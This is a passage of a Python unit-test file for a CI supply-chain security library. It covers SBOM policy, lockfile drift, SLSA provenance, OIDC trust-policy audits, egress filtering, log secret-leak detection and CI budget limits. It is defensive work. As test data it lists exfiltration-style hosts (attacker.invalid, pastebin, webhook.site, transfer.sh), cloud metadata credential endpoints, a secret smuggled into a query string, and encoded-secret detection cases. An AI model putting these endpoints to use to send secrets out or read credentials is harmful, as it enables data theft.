        comps = [slsa.SBOMComponent("pydantic", "2.10.0", "pkg:pypi/pydantic@2.10.0", "MIT", DIGEST_64_A, (), 0.0)]
        res = slsa.evaluate_sbom_policy(comps)
        self.assertTrue(res["passed"])
        self.assertEqual(res["violation_count"], 0)

    def test_124_sbom_policy_blocks_agpl(self) -> None:
        comps = [slsa.SBOMComponent("copyleft-lib", "1.0.0", "pkg:pypi/copyleft-lib@1.0.0", "AGPL-3.0-only", DIGEST_64_A)]
        res = slsa.evaluate_sbom_policy(comps)
        self.assertFalse(res["passed"])
        self.assertEqual(res["violations"][0]["code"], "LICENSE_DENIED")

    def test_125_sbom_policy_blocks_high_cvss(self) -> None:
        comps = [slsa.SBOMComponent("vuln-pkg", "1.2.3", "pkg:npm/vuln-pkg@1.2.3", "MIT", DIGEST_64_A, ("CVE-2027-0001",), 8.8)]
        res = slsa.evaluate_sbom_policy(comps, max_allowed_cvss=7.0)
        self.assertFalse(res["passed"])
        self.assertEqual(res["violations"][0]["code"], "CVE_THRESHOLD_EXCEEDED")

    def test_126_sbom_policy_allows_below_cvss(self) -> None:
        comps = [slsa.SBOMComponent("low-pkg", "1.2.3", "pkg:npm/low-pkg@1.2.3", "MIT", DIGEST_64_A, ("CVE-2027-0002",), 4.2)]
        res = slsa.evaluate_sbom_policy(comps, max_allowed_cvss=7.0)
        self.assertTrue(res["passed"])

    def test_127_sbom_policy_blocks_missing_sha256(self) -> None:
        comps = [slsa.SBOMComponent("nohash", "1.0.0", "pkg:pypi/nohash@1.0.0", "Apache-2.0", "")]
        res = slsa.evaluate_sbom_policy(comps, require_hashes=True)
        self.assertFalse(res["passed"])
        self.assertEqual(res["violations"][0]["code"], "MISSING_SHA256")

    def test_128_sbom_policy_blocks_unpinned_purl(self) -> None:
        comps = [slsa.SBOMComponent("unpinned", "1.0.0", "pkg:pypi/unpinned", "MIT", DIGEST_64_A)]
        res = slsa.evaluate_sbom_policy(comps)
        self.assertFalse(res["passed"])
        self.assertEqual(res["violations"][0]["code"], "PURL_UNPINNED")

    def test_129_lockfile_clean_exact_match(self) -> None:
        res = slsa.audit_lockfile_drift(
            {"zod": "3.24.1", "hono": "4.6.0"},
            {"zod": {"version": "3.24.1", "sha256": DIGEST_64_A}, "hono": {"version": "4.6.0", "sha256": DIGEST_64_B}},
        )
        self.assertTrue(res["clean"])

    def test_130_lockfile_detects_caret_range(self) -> None:
        res = slsa.audit_lockfile_drift({"zod": "^3.24.1"}, {"zod": {"version": "3.24.1", "sha256": DIGEST_64_A}})
        self.assertFalse(res["clean"])
        self.assertEqual(res["issues"][0]["code"], "FLOATING_RANGE")

    def test_131_lockfile_detects_version_drift(self) -> None:
        res = slsa.audit_lockfile_drift({"zod": "3.24.1"}, {"zod": {"version": "3.24.9", "sha256": DIGEST_64_A}})
        self.assertFalse(res["clean"])
        self.assertEqual(res["issues"][0]["code"], "VERSION_DRIFT")

    def test_132_lockfile_detects_missing_in_lock(self) -> None:
        res = slsa.audit_lockfile_drift({"zod": "3.24.1"}, {})
        self.assertFalse(res["clean"])
        self.assertEqual(res["issues"][0]["code"], "MISSING_IN_LOCK")

    def test_133_lockfile_detects_undeclared_extra(self) -> None:
        res = slsa.audit_lockfile_drift(
            {"zod": "3.24.1"},
            {"zod": {"version": "3.24.1", "sha256": DIGEST_64_A}, "sneaky": {"version": "0.1.0", "sha256": DIGEST_64_B}},
        )
        self.assertFalse(res["clean"])
        self.assertEqual(res["issues"][0]["code"], "UNDECLARED_LOCK_ENTRY")

    def test_134_lockfile_detects_bad_hash(self) -> None:
        res = slsa.audit_lockfile_drift({"zod": "3.24.1"}, {"zod": {"version": "3.24.1", "sha256": "deadbeef"}})
        self.assertFalse(res["clean"])
        self.assertEqual(res["issues"][0]["code"], "INVALID_HASH")

    def test_135_multi_subject_slsa_verification(self) -> None:
        s1 = slsa.ArtifactSubject("bin-linux", DIGEST_64_A)
        s2 = slsa.ArtifactSubject("bin-darwin", DIGEST_64_B)
        stmt = slsa.build_slsa_statement(
            subjects=[s1, s2], builder_id=self.builder, build_type="t", repo_uri=self.repo,
            commit_sha=SHA_B, workflow_path="rel.yml", invocation_id="2", started_on="s", finished_on="f",
        )
        env = slsa.sign_dsse_envelope(stmt, self.key)
        ok, _ = slsa.verify_dsse_provenance(
            env, signing_key=self.key, expected_artifact_name="bin-darwin",
            expected_sha256=DIGEST_64_B, allowed_builders={self.builder}, allowed_repos={self.repo},
        )
        self.assertTrue(ok)


class TestSLSAParametrizedEdgeCases(unittest.TestCase):
    pass


def _add_slsa_edge_tests() -> None:
    purls = [
        ("pkg:golang/github.com/gin-gonic/gin@v1.10.0", "golang", "gin", "v1.10.0"),
        ("pkg:cargo/serde@1.0.215", "cargo", "serde", "1.0.215"),
        ("pkg:maven/org.apache.logging.log4j/log4j-core@2.24.1", "maven", "log4j-core", "2.24.1"),
        ("pkg:oci/alpine@sha256:abcdef", "oci", "alpine", "sha256:abcdef"),
        ("pkg:github/actions/checkout@v4", "github", "checkout", "v4"),
        ("pkg:pypi/cryptography@44.0.0", "pypi", "cryptography", "44.0.0"),
        ("pkg:npm/next@15.2.0", "npm", "next", "15.2.0"),
        ("pkg:deb/debian/openssl@3.0.15", "deb", "openssl", "3.0.15"),
        ("pkg:gem/rails@8.0.1", "gem", "rails", "8.0.1"),
        ("pkg:nuget/Newtonsoft.Json@13.0.3", "nuget", "Newtonsoft.Json", "13.0.3"),
    ]
    for idx, (purl, ptype, name, ver) in enumerate(purls, 136):
        def _mk(pu=purl, pt=ptype, nm=name, vr=ver):
            def _t(self: unittest.TestCase) -> None:
                parsed = slsa.parse_purl(pu)
                self.assertEqual(parsed["type"], pt)
                self.assertEqual(parsed["name"], nm)
                self.assertEqual(parsed["version"], vr)
            return _t
        setattr(TestSLSAParametrizedEdgeCases, f"test_{idx:03d}_purl_{ptype}", _mk())

    floating_specs = ["^1.0.0", "~2.3.0", ">=3.0.0", "<4.0.0", "*", "latest"]
    for idx, spec in enumerate(floating_specs, 146):
        def _mk_f(sp=spec):
            def _t(self: unittest.TestCase) -> None:
                r = slsa.audit_lockfile_drift({"lib": sp}, {"lib": {"version": "1.0.0", "sha256": DIGEST_64_A}})
                self.assertFalse(r["clean"])
            return _t
        setattr(TestSLSAParametrizedEdgeCases, f"test_{idx:03d}_floating_spec_{idx}", _mk_f())

    denied_lics = ["AGPL-3.0-only", "GPL-3.0-only", "SSPL-1.0", "UNKNOWN"]
    for idx, lic in enumerate(denied_lics, 152):
        def _mk_l(lc=lic):
            def _t(self: unittest.TestCase) -> None:
                c = slsa.SBOMComponent("pkg", "1.0.0", "pkg:npm/pkg@1.0.0", lc, DIGEST_64_A)
                r = slsa.evaluate_sbom_policy([c])
                self.assertFalse(r["passed"])
            return _t
        setattr(TestSLSAParametrizedEdgeCases, f"test_{idx:03d}_denied_license_{idx}", _mk_l())

    allowed_lics = ["MIT", "Apache-2.0", "BSD-3-Clause", "ISC", "BSD-2-Clause"]
    for idx, lic in enumerate(allowed_lics, 156):
        def _mk_al(lc=lic):
            def _t(self: unittest.TestCase) -> None:
                c = slsa.SBOMComponent("pkg", "1.0.0", "pkg:npm/pkg@1.0.0", lc, DIGEST_64_A)
                r = slsa.evaluate_sbom_policy([c])
                self.assertTrue(r["passed"])
            return _t
        setattr(TestSLSAParametrizedEdgeCases, f"test_{idx:03d}_allowed_license_{idx}", _mk_al())


_add_slsa_edge_tests()


class TestOIDCRunnerGovernanceAndFinOps(unittest.TestCase):
    def setUp(self) -> None:
        self.strict_rule = oidc.TrustPolicyRule(
            cloud_provider="aws",
            allowed_audience="sts.amazonaws.com",
            subject_pattern="repo:acme/payments:environment:production",
            require_environment=True,
            max_token_ttl_seconds=900,
        )
        self.valid_claims = oidc.OIDCTokenClaims(
            iss=oidc.GITHUB_OIDC_ISSUER,
            aud="sts.amazonaws.com",
            sub="repo:acme/payments:environment:production",
            repository="acme/payments",
            repository_owner="acme",
            ref="refs/heads/main",
            environment="production",
            job_workflow_ref="acme/payments/.github/workflows/deploy.yml@refs/heads/main",
            iat=1_750_000_000,
            exp=1_750_000_600,
        )

    def test_161_strict_trust_policy_zero_findings(self) -> None:
        self.assertEqual(oidc.audit_oidc_trust_policy(self.strict_rule), [])

    def test_162_global_wildcard_critical(self) -> None:
        r = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", "*")
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_GLOBAL_WILDCARD", codes)

    def test_163_org_wide_wildcard_high(self) -> None:
        r = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", "repo:acme/*:environment:production")
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_ORG_WIDE_WILDCARD", codes)

    def test_164_unrestricted_ref_wildcard_high(self) -> None:
        r = oidc.TrustPolicyRule("gcp", "https://iam.googleapis.com/x", "repo:acme/payments:*")
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_UNRESTRICTED_REF", codes)

    def test_165_missing_env_pin_flagged(self) -> None:
        r = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", "repo:acme/payments:ref:refs/heads/main", require_environment=True)
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_MISSING_ENVIRONMENT_PIN", codes)

    def test_166_excessive_ttl_flagged(self) -> None:
        r = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", "repo:acme/payments:environment:production", max_token_ttl_seconds=7200)
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_EXCESSIVE_TTL", codes)

    def test_167_wildcard_audience_critical(self) -> None:
        r = oidc.TrustPolicyRule("azure", "*", "repo:acme/payments:environment:production")
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_WILDCARD_AUDIENCE", codes)

    def test_168_missing_repo_prefix_flagged(self) -> None:
        r = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", "environment:production")
        codes = {f["code"] for f in oidc.audit_oidc_trust_policy(r)}
        self.assertIn("OIDC_MISSING_REPO_PREFIX", codes)

    def test_169_valid_oidc_claims_pass(self) -> None:
        ok, errs = oidc.verify_oidc_claims(
            self.valid_claims,
            self.strict_rule,
            now_epoch=1_750_000_100,
            allowed_workflow_prefixes=("acme/payments/.github/workflows/deploy.yml@",),
        )
        self.assertTrue(ok)
        self.assertEqual(errs, [])

    def test_170_bad_issuer_rejected(self) -> None:
        c = oidc.OIDCTokenClaims(**{**self.valid_claims.__dict__, "iss": "https://evil.example"})
        ok, _ = oidc.verify_oidc_claims(c, self.strict_rule, now_epoch=1_750_000_100)
        self.assertFalse(ok)

    def test_171_bad_audience_rejected(self) -> None:
        c = oidc.OIDCTokenClaims(**{**self.valid_claims.__dict__, "aud": "wrong.aud"})
        ok, _ = oidc.verify_oidc_claims(c, self.strict_rule, now_epoch=1_750_000_100)
        self.assertFalse(ok)

    def test_172_expired_token_rejected(self) -> None:
        ok, errs = oidc.verify_oidc_claims(self.valid_claims, self.strict_rule, now_epoch=1_750_000_700)
        self.assertFalse(ok)
        self.assertTrue(any("expired" in e.lower() for e in errs))

    def test_173_future_iat_rejected(self) -> None:
        ok, errs = oidc.verify_oidc_claims(self.valid_claims, self.strict_rule, now_epoch=1_749_999_000)
        self.assertFalse(ok)
        self.assertTrue(any("future" in e.lower() for e in errs))

    def test_174_ttl_exceeding_max_rejected(self) -> None:
        c = oidc.OIDCTokenClaims(**{**self.valid_claims.__dict__, "exp": 1_750_005_000})
        ok, _ = oidc.verify_oidc_claims(c, self.strict_rule, now_epoch=1_750_000_100)
        self.assertFalse(ok)

    def test_175_subject_mismatch_rejected(self) -> None:
        c = oidc.OIDCTokenClaims(**{**self.valid_claims.__dict__, "sub": "repo:acme/payments:environment:staging"})
        ok, _ = oidc.verify_oidc_claims(c, self.strict_rule, now_epoch=1_750_000_100)
        self.assertFalse(ok)

    def test_176_empty_environment_rejected_when_required(self) -> None:
        c = oidc.OIDCTokenClaims(**{**self.valid_claims.__dict__, "environment": ""})
        ok, _ = oidc.verify_oidc_claims(c, self.strict_rule, now_epoch=1_750_000_100)
        self.assertFalse(ok)

    def test_177_disallowed_workflow_ref_rejected(self) -> None:
        ok, _ = oidc.verify_oidc_claims(
            self.valid_claims,
            self.strict_rule,
            now_epoch=1_750_000_100,
            allowed_workflow_prefixes=("acme/payments/.github/workflows/release.yml@",),
        )
        self.assertFalse(ok)

    def test_178_egress_allows_github_https(self) -> None:
        r = oidc.evaluate_egress_request("https://api.github.com/repos/acme/app")
        self.assertTrue(r["allowed"])

    def test_179_egress_allows_subdomain_of_allowlisted(self) -> None:
        r = oidc.evaluate_egress_request("https://pkg.ghcr.io/v2/acme/img")
        self.assertTrue(r["allowed"])

    def test_180_egress_blocks_http_plaintext(self) -> None:
        r = oidc.evaluate_egress_request("http://pypi.org/simple/")
        self.assertFalse(r["allowed"])

    def test_181_egress_blocks_unknown_domain(self) -> None:
        r = oidc.evaluate_egress_request("https://exfil.attacker.invalid/drop")
        self.assertFalse(r["allowed"])

    def test_182_egress_blocks_aws_metadata_ip(self) -> None:
        r = oidc.evaluate_egress_request("https://169.254.169.254/latest/meta-data/")
        self.assertFalse(r["allowed"])
        self.assertIn("metadata", r["reason"].lower())

    def test_183_egress_blocks_rfc1918_ip(self) -> None:
        r = oidc.evaluate_egress_request("https://10.0.0.5/internal")
        self.assertFalse(r["allowed"])

    def test_184_egress_blocks_loopback_ip(self) -> None:
        r = oidc.evaluate_egress_request("https://127.0.0.1:8080/admin")
        self.assertFalse(r["allowed"])

    def test_185_egress_blocks_public_raw_ip(self) -> None:
        r = oidc.evaluate_egress_request("https://8.8.8.8/dns-query")
        self.assertFalse(r["allowed"])

    def test_186_egress_blocks_query_token_exfil(self) -> None:
        r = oidc.evaluate_egress_request("https://api.github.com/ping?aws_secret=abc123456")
        self.assertFalse(r["allowed"])

    def test_187_egress_blocks_non_http_scheme(self) -> None:
        r = oidc.evaluate_egress_request("ftp://github.com/file")
        self.assertFalse(r["allowed"])

    def test_188_detect_raw_secret_in_log(self) -> None:
        sec = "synth-secret-value-998877"
        leaks = oidc.detect_log_secret_leak(f"line1\nleaked={sec}\nline3", [sec])
        self.assertEqual(leaks[0]["encoding"], "RAW_SECRET")

    def test_189_detect_base64_secret_in_log(self) -> None:
        sec = "synth-secret-value-112233"
        enc = base64.b64encode(sec.encode()).decode()
        leaks = oidc.detect_log_secret_leak(f"encoded={enc}", [sec])
        self.assertEqual(leaks[0]["encoding"], "BASE64_ENCODED")

    def test_190_detect_double_base64_secret_in_log(self) -> None:
        sec = "synth-secret-value-445566"
        enc1 = base64.b64encode(sec.encode()).decode()
        enc2 = base64.b64encode(enc1.encode()).decode()
        leaks = oidc.detect_log_secret_leak(f"double={enc2}", [sec])
        self.assertTrue(any(x["encoding"] == "DOUBLE_BASE64_ENCODED" for x in leaks))

    def test_191_detect_hex_secret_in_log(self) -> None:
        sec = "synth-secret-value-778899"
        leaks = oidc.detect_log_secret_leak(f"hex={sec.encode().hex()}", [sec])
        self.assertEqual(leaks[0]["encoding"], "HEX_ENCODED")

    def test_192_clean_log_zero_leaks(self) -> None:
        leaks = oidc.detect_log_secret_leak("all builds green 100%", ["synth-secret-value-000000"])
        self.assertEqual(leaks, [])

    def test_193_finops_normal_state_within_free_tier(self) -> None:
        r = oidc.evaluate_ci_finops_budget(ubuntu_min=1500, storage_gb=10, monthly_budget_usd=100)
        self.assertEqual(r["billable_ubuntu_min"], 0.0)
        self.assertEqual(r["circuit_state"], "NORMAL")

    def test_194_finops_throttle_state_85_pct(self) -> None:
        # 2000 free + 10000 billable ubuntu ($80) + 20GB ($5) = $85 on $100 budget
        r = oidc.evaluate_ci_finops_budget(ubuntu_min=12000, storage_gb=20, monthly_budget_usd=100)
        self.assertEqual(r["circuit_state"], "THROTTLE")
        self.assertAlmostEqual(r["utilization_pct"], 85.0)

    def test_195_finops_circuit_open_on_macos_spike(self) -> None:
        # 4000 macOS min * $0.08 = $320 > $250 budget
        r = oidc.evaluate_ci_finops_budget(macos_min=4000, monthly_budget_usd=250)
        self.assertEqual(r["circuit_state"], "CIRCUIT_OPEN")
        self.assertGreaterEqual(r["utilization_pct"], 100.0)

    def test_196_finops_negative_usage_raises(self) -> None:
        with self.assertRaises(ValueError):
            oidc.evaluate_ci_finops_budget(ubuntu_min=-5)

    def test_197_finops_zero_budget_raises(self) -> None:
        with self.assertRaises(ValueError):
            oidc.evaluate_ci_finops_budget(monthly_budget_usd=0)

    def test_198_finops_windows_and_4core_math(self) -> None:
        r = oidc.evaluate_ci_finops_budget(ubuntu_4core_min=1000, windows_min=1000, monthly_budget_usd=100)
        # 1000*0.016 + 1000*0.016 = 32.0
        self.assertAlmostEqual(r["compute_usd"], 32.0)
        self.assertEqual(r["circuit_state"], "NORMAL")

    def test_199_finops_exact_80_pct_boundary_is_throttle(self) -> None:
        r = oidc.evaluate_ci_finops_budget(macos_min=1000, monthly_budget_usd=100)
        self.assertEqual(r["circuit_state"], "THROTTLE")

    def test_200_finops_exact_100_pct_boundary_is_open(self) -> None:
        r = oidc.evaluate_ci_finops_budget(macos_min=1250, monthly_budget_usd=100)
        self.assertEqual(r["circuit_state"], "CIRCUIT_OPEN")


class TestOIDCAndEgressMatrix(unittest.TestCase):
    pass


def _add_oidc_matrix_tests() -> None:
    allowed_urls = [
        "https://github.com/acme/repo",
        "https://api.github.com/graphql",
        "https://objects.githubusercontent.com/blob/1",
        "https://ghcr.io/v2/acme/api/manifests/latest",
        "https://registry.npmjs.org/zod",
        "https://pypi.org/simple/pytest/",
        "https://files.pythonhosted.org/packages/a.whl",
        "https://uploads.github.com/releases",
        "https://sub.pypi.org/v1",
        "https://cdn.ghcr.io/layers/1",
    ]
    for idx, url in enumerate(allowed_urls, 201):
        def _mk(u=url):
            def _t(self: unittest.TestCase) -> None:
                self.assertTrue(oidc.evaluate_egress_request(u)["allowed"])
            return _t
        setattr(TestOIDCAndEgressMatrix, f"test_{idx:03d}_egress_allow_{idx}", _mk())

    blocked_urls = [
        "https://pastebin.com/raw/abc",
        "https://webhook.site/1234",
        "https://transfer.sh/secret",
        "https://192.168.1.10/api",
        "https://172.16.0.5/metrics",
        "https://169.254.170.2/v2/credentials",
        "https://[::1]/local",
        "http://github.com/insecure",
        "https://evil-github.com/phish",
        "https://pypi.org.attacker.example/pkg",
    ]
    for idx, url in enumerate(blocked_urls, 211):
        def _mk_b(u=url):
            def _t(self: unittest.TestCase) -> None:
                self.assertFalse(oidc.evaluate_egress_request(u)["allowed"])
            return _t
        setattr(TestOIDCAndEgressMatrix, f"test_{idx:03d}_egress_block_{idx}", _mk_b())

    bad_subjects = [
        "*",
        "repo:*",
        "repo:*/*:*",
        "repo:acme/*:*",
        "repo:acme/*:ref:refs/heads/main",
        "repo:acme/payments:*",
        "repo:acme/payments:ref:refs/heads/*",
        "ref:refs/heads/main",
        "repo:other-org/*:environment:prod",
        "repo:acme/payments:pull_request",
    ]
    for idx, sub in enumerate(bad_subjects, 221):
        def _mk_s(s=sub):
            def _t(self: unittest.TestCase) -> None:
                rule = oidc.TrustPolicyRule("aws", "sts.amazonaws.com", s, require_environment=True)
                self.assertGreater(len(oidc.audit_oidc_trust_policy(rule)), 0)
            return _t
        setattr(TestOIDCAndEgressMatrix, f"test_{idx:03d}_bad_oidc_sub_{idx}", _mk_s())


_add_oidc_matrix_tests()


if __name__ == "__main__":
    unittest.main()
